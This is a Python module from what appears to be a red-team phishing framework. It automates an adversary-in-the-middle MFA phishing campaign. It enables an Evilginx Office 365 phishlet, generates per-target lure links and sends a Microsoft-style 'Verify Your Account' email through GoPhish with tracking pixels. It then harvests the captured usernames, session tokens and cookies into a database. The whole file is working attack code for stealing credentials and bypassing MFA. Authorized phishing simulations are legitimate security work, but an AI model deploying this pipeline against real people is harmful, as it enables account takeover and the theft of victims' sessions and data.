from __future__ import annotations

import json
import uuid
from datetime import datetime, timezone
from typing import Any

import aiosqlite

from phishloom.core.tracking import create_token, record_event
from phishloom.db.models import ChannelCode, EventType
from phishloom.integrations.evilginx_client import EvilginxClient
from phishloom.integrations.gophish_client import GoPhishClient
from phishloom.modules.base import ArmResult, ScenarioModule


class AitmMfaModule(ScenarioModule):
    name = "aitm_mfa"
    required_integrations = ["gophish", "evilginx"]

    async def arm(
        self,
        campaign: dict,
        targets: list[dict],
        config: dict,
        db: aiosqlite.Connection,
        resources: Any,
    ) -> ArmResult:
        ev = EvilginxClient(resources.evilginx_container)

        phishlet = config.get("phishlet", "o365")
        hostname = config.get("evilginx_hostname", "")
        redirect_url = config.get("post_capture_redirect", "https://www.microsoft.com")
        smtp_config = config.get("sending_profile", {})

        try:
            await ev.enable_phishlet(phishlet, hostname)
        except Exception as e:
            return ArmResult(success=False, error=f"Evilginx phishlet enable failed: {e}")

        target_lures: dict[str, dict] = {}
        token_map: dict[str, str] = {}

        for tgt in targets:
            ex_token = await create_token(db, campaign["id"], tgt["id"], ChannelCode.EVILGINX)
            ep_token = await create_token(db, campaign["id"], tgt["id"], ChannelCode.EMAIL_PIXEL)
            css_token = await create_token(db, campaign["id"], tgt["id"], ChannelCode.CSS_BG)
            asset_token = await create_token(db, campaign["id"], tgt["id"], ChannelCode.ASSET)

            try:
                lure_url = await ev.create_lure(phishlet, redirect_url, ex_token)
            except Exception as e:
                return ArmResult(success=False, error=f"Evilginx lure creation failed for {tgt['email']}: {e}")

            target_lures[tgt["id"]] = {
                "lure_url": lure_url,
                "ex_token": ex_token,
                "ep_token": ep_token,
                "css_token": css_token,
                "asset_token": asset_token,
            }
            token_map[tgt["id"]] = ex_token

        base_url = resources.tracking_base_url
        email_html = self._build_email_html(targets, target_lures, base_url, config)

        try:
            async with GoPhishClient(resources.gophish_url, resources.gophish_api_key) as gp:
                smtp_id = await gp.create_sending_profile(smtp_config)
                gp_targets = [
                    {
                        "first_name": t.get("first_name", ""),
                        "last_name": t.get("last_name", ""),
                        "email": t["email"],
                        "position": t.get("position", ""),
                    }
                    for t in targets
                ]
                group_id = await gp.create_group(f"AitM-{campaign['id'][:8]}", gp_targets)
                template_id = await gp.create_template(
                    name=f"AitM-{campaign['id'][:8]}",
                    subject=config.get("email_subject", "Action Required: Verify Your Account"),
                    html=email_html,
                )
                page_id = await gp.create_landing_page(
                    name=f"AitM-LP-{campaign['id'][:8]}",
                    html="<html><body>Redirecting...</body></html>",
                )
        except Exception as e:
            return ArmResult(success=False, error=f"GoPhish setup failed: {e}")

        return ArmResult(
            success=True,
            gophish_ids={
                "smtp_id": smtp_id,
                "group_id": group_id,
                "template_id": template_id,
                "page_id": page_id,
            },
            tokens=token_map,
            extra={"target_lures": target_lures, "phishlet": phishlet},
        )

    async def launch(
        self,
        campaign: dict,
        arm_result: ArmResult,
        db: aiosqlite.Connection,
        resources: Any,
    ) -> None:
        ids = arm_result.gophish_ids
        async with GoPhishClient(resources.gophish_url, resources.gophish_api_key) as gp:
            gp_campaign_id = await gp.create_campaign(
                name=f"Phishloom-AitM-{campaign['id'][:8]}",
                template_id=ids["template_id"],
                page_id=ids["page_id"],
                smtp_id=ids["smtp_id"],
                group_id=ids["group_id"],
            )
        await db.execute(
            "UPDATE campaigns SET gophish_campaign_id = ? WHERE id = ?",
            (gp_campaign_id, campaign["id"]),
        )
        await db.commit()

    async def poll(
        self,
        campaign: dict,
        db: aiosqlite.Connection,
        resources: Any,
    ) -> list[dict]:
        ev = EvilginxClient(resources.evilginx_container)
        new_events = []

        try:
            sessions = await ev.get_sessions()
        except Exception:
            return []

        for sess in sessions:
            detail = await ev.get_session_detail(sess["id"])
            if not detail:
                continue

            tracking_token = self._extract_tracking_token(detail)
            if not tracking_token:
                continue

            async with db.execute(
                "SELECT * FROM evilginx_sessions WHERE id = ?", (str(sess["id"]),)
            ) as cur:
                existing = await cur.fetchone()
            if existing:
                continue

            async with db.execute(
                "SELECT campaign_id, target_id FROM tokens WHERE token = ?",
                (tracking_token,),
            ) as cur:
                token_row = await cur.fetchone()

            target_id = token_row["target_id"] if token_row else None

            now = datetime.now(timezone.utc).isoformat()
            await db.execute(
                """INSERT INTO evilginx_sessions
                   (id, campaign_id, target_id, phishlet, username, tokens, cookies, user_agent, source_ip, captured_at)
                   VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)""",
                (
                    str(sess["id"]),
                    campaign["id"],
                    target_id,
                    sess.get("phishlet", ""),
                    detail.get("username"),
                    json.dumps(detail.get("tokens", {})),
                    json.dumps(detail.get("cookies", {})),
                    detail.get("user_agent"),
                    sess.get("remote_addr"),
                    now,
                ),
            )

            if tracking_token and target_id:
                await record_event(
                    db, tracking_token, EventType.SESSION_CAPTURED,
                    source_ip=sess.get("remote_addr"),
                    metadata={"phishlet": sess.get("phishlet"), "session_id": sess["id"]},
                )
                new_events.append({"type": "session_captured", "target_id": target_id})

        await db.commit()
        return new_events

    async def teardown(
        self,
        campaign: dict,
        arm_result: ArmResult,
        db: aiosqlite.Connection,
        resources: Any,
    ) -> None:
        ev = EvilginxClient(resources.evilginx_container)
        ids = arm_result.gophish_ids

        async with GoPhishClient(resources.gophish_url, resources.gophish_api_key) as gp:
            if campaign.get("gophish_campaign_id"):
                try:
                    await gp.complete_campaign(campaign["gophish_campaign_id"])
                except Exception:
                    pass
            if ids.get("group_id"):
                try:
                    await gp.delete_group(ids["group_id"])
                except Exception:
                    pass
            if ids.get("template_id"):
                try:
                    await gp.delete_template(ids["template_id"])
                except Exception:
                    pass
            if ids.get("page_id"):
                try:
                    await gp.delete_landing_page(ids["page_id"])
                except Exception:
                    pass

        phishlet = arm_result.extra.get("phishlet")
        if phishlet:
            try:
                lures = await ev.list_lures()
                for lure in lures:
                    if lure.get("phishlet") == phishlet:
                        await ev.delete_lure(lure["id"])
                await ev.disable_phishlet(phishlet)
            except Exception:
                pass

    def _extract_tracking_token(self, detail: dict) -> str | None:
        for val in detail.values():
            if isinstance(val, str) and val.startswith(("http", "https")):
                if "?t=" in val:
                    return val.split("?t=")[-1].split("&")[0]
        return None

    def _build_email_html(
        self,
        targets: list[dict],
        target_lures: dict,
        base_url: str,
        config: dict,
    ) -> str:
        subject = config.get("email_subject", "Action Required: Verify Your Account")
        first_target = targets[0] if targets else {}

        # Use first target's lure as template (GoPhish will personalize per recipient)
        first_lures = target_lures.get(first_target.get("id", ""), {})
        lure_url = first_lures.get("lure_url", "#")
        ep_token = first_lures.get("ep_token", "")
        css_token = first_lures.get("css_token", "")
        asset_token = first_lures.get("asset_token", "")

        return f"""<!DOCTYPE html>
<html>
<head><meta charset="utf-8"></head>
<body style="margin:0;padding:0;font-family:Segoe UI,Arial,sans-serif;background:#f3f2f1;">
<img src="{base_url}/t/px/{ep_token}" width="1" height="1" alt="" style="display:block;height:1px;width:1px;">
<div style="background-image:url('{base_url}/t/css/{css_token}');height:1px;width:1px;position:absolute;opacity:0;"></div>
<table width="100%" cellpadding="0" cellspacing="0">
  <tr><td align="center" style="padding:40px 20px;">
    <table width="600" cellpadding="0" cellspacing="0" style="background:#fff;border-radius:4px;box-shadow:0 2px 8px rgba(0,0,0,.1);">
      <tr><td style="padding:40px;">
        <img src="{base_url}/t/asset/{asset_token}/logo.png" height="40" alt="Company" style="margin-bottom:24px;">
        <p style="font-size:14px;color:#323130;line-height:1.5;">
          Dear {{{{.FirstName}}}},<br><br>
          {subject}. Please verify your account access immediately.
        </p>
        <p style="text-align:center;margin:32px 0;">
          <a href="{lure_url}" style="background:#0067b8;color:#fff;padding:12px 28px;border-radius:2px;text-decoration:none;font-size:15px;font-weight:600;">
            Verify Account &rarr;
          </a>
        </p>
        <p style="font-size:12px;color:#605e5c;">
          If you did not request this, please contact IT Security immediately.
        </p>
      </td></tr>
    </table>
  </td></tr>
</table>
</body>
</html>"""
